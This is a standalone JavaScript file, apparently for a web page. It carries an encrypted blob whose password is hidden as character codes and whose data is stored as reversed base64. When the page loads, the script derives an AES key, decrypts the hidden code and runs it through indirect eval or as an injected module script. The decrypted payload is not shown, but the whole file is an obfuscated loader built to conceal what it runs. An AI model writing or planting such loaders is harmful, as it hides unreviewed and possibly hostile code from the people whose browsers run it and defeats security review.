(function(){
"use strict";
var P=[
"==w23Tye/bE7g2Evn/ze735VUv8yRWgz9zZovuK4Iti7nj+vf0EwHSHS29NWRizA02qLMY0DBN1QO+k+ZWjASI4vQnxrVu7cFeUjeO0fp9yr5EB/zOn4IccT+ZAzczy0iWiBoI7fIv40pVJ25AGgau8B74tS+AlAmdrTLqMNQTlvc6t1yDy9bE/PkMOyQb2/NL+iZ5xd/KLNX8GMRSrYJf1dotLm368Tj3q1yl2XWcdc5EfSOGL0kTBlpRdNIsBBKqIITPFmgP0Dahkc8UhwjYT+9X6iavnq55lkKKMhlgD4xKiXQ0hiZTIBVsSuZJYvi5C5c0ohyTBPG2wv+8gK8QzRqzA8t5HevjWh2okYB1PKgzoVIM/7jNBflJ/bHlgS9S4KYqt2eyf3fMLwWz8zWpXHAqa1aFd0K23eHYsjjY8YTJWkSCftYmGNRxJhfQyW5GtVlQdsyVQJJLxIsJCfeG6D9cNxXlM490MHfqKHj3KCXirZabyAERGGHcP963nqdivoKbiN1sIVerIWcpN5L0bfGHGJ8h3VnCMzPchVLBCLQsZaLB4RM9YC9lLfvDBpc1ZHiYpz0hMrlpicYXmg"
];
var KA=[83,101,82,87,100,70,81,71,75,106,75,99,116,81,120,104,66,57,79,35,33,90,115,70,48,105,97,84,78,64,105,68,77,87,121,53,78,79,100,103,71,101,73,53,105,90,51,50];
function b64ToU8(s){var bin=atob(s);var u=new Uint8Array(bin.length);for(var i=0;i<bin.length;i++)u[i]=bin.charCodeAt(i);return u;}
async function run(){
  var full="";for(var i=0;i<P.length;i++)full+=P[i];
  var comb=b64ToU8(full.split("").reverse().join(""));
  var salt=comb.slice(0,16),iv=comb.slice(16,28),ct=comb.slice(28);
  var pass=KA.map(function(c){return String.fromCharCode(c);}).join("");
  var enc=new TextEncoder();
  var base=await crypto.subtle.importKey("raw",enc.encode(pass),{name:"PBKDF2"},false,["deriveKey"]);
  var key=await crypto.subtle.deriveKey({name:"PBKDF2",salt:salt,iterations:100000,hash:"SHA-256"},base,{name:"AES-GCM",length:256},false,["decrypt"]);
  var pt=await crypto.subtle.decrypt({name:"AES-GCM",iv:iv},key,ct);
  var src=new TextDecoder("utf-8").decode(new Uint8Array(pt));
  if(/\b(import|export)\b/.test(src)){
    var blob=new Blob([src],{type:"application/javascript"});
    var url=URL.createObjectURL(blob);
    var s=document.createElement("script"); s.type="module"; s.src=url;
    document.head.appendChild(s);
  } else {
    try{ (0,eval)(src); }catch(e){ console.error("js load err", e); }
  }
}
if(document.readyState==="loading"){ document.addEventListener("DOMContentLoaded", run); } else { run(); }
})();
